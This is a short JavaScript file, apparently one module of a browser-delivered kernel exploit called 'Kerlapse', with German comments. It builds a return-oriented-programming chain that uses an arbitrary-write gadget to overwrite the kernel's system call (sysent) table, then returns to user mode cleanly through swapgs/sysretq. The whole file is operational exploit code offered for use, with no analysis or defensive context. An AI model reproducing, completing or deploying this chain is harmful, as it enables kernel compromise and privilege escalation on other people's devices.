window.KerlapseRop = {
    buildChain: function(userRip, userRsp) {
        let OFF = window.KerlapseOffsets;
        let ropChain = new BigUint64Array(OFF.ARRAY_ELEMENTS);
        
        window.addLog('info', '[ROP] Baue Sysent-Overwrite Chain...');
        
        // 1. Sysent-Tabelle mit unserem Clean-Exit-Gadget überschreiben
        ropChain[0] = OFF.POP_RBX;
        ropChain[1] = OFF.SYSENT_TABLE;
        ropChain[2] = OFF.POP_RAX;
        ropChain[3] = OFF.SWAPGS_SYSRETQ; // Wert, der in die Sysent-Tabelle geschrieben wird
        ropChain[4] = OFF.ARBITRARY_WRITE; // mov [rbx], rax
        
        // 2. Sauberer Exit
        ropChain[5] = OFF.POP_RCX;
        ropChain[6] = userRip; 
        ropChain[7] = OFF.POP_R11;
        ropChain[8] = 0x202n; // RFLAGS
        ropChain[9] = OFF.POP_RSP;
        ropChain[10] = userRsp;
        ropChain[11] = OFF.SWAPGS_SYSRETQ;
        
        return ropChain;
    }
};
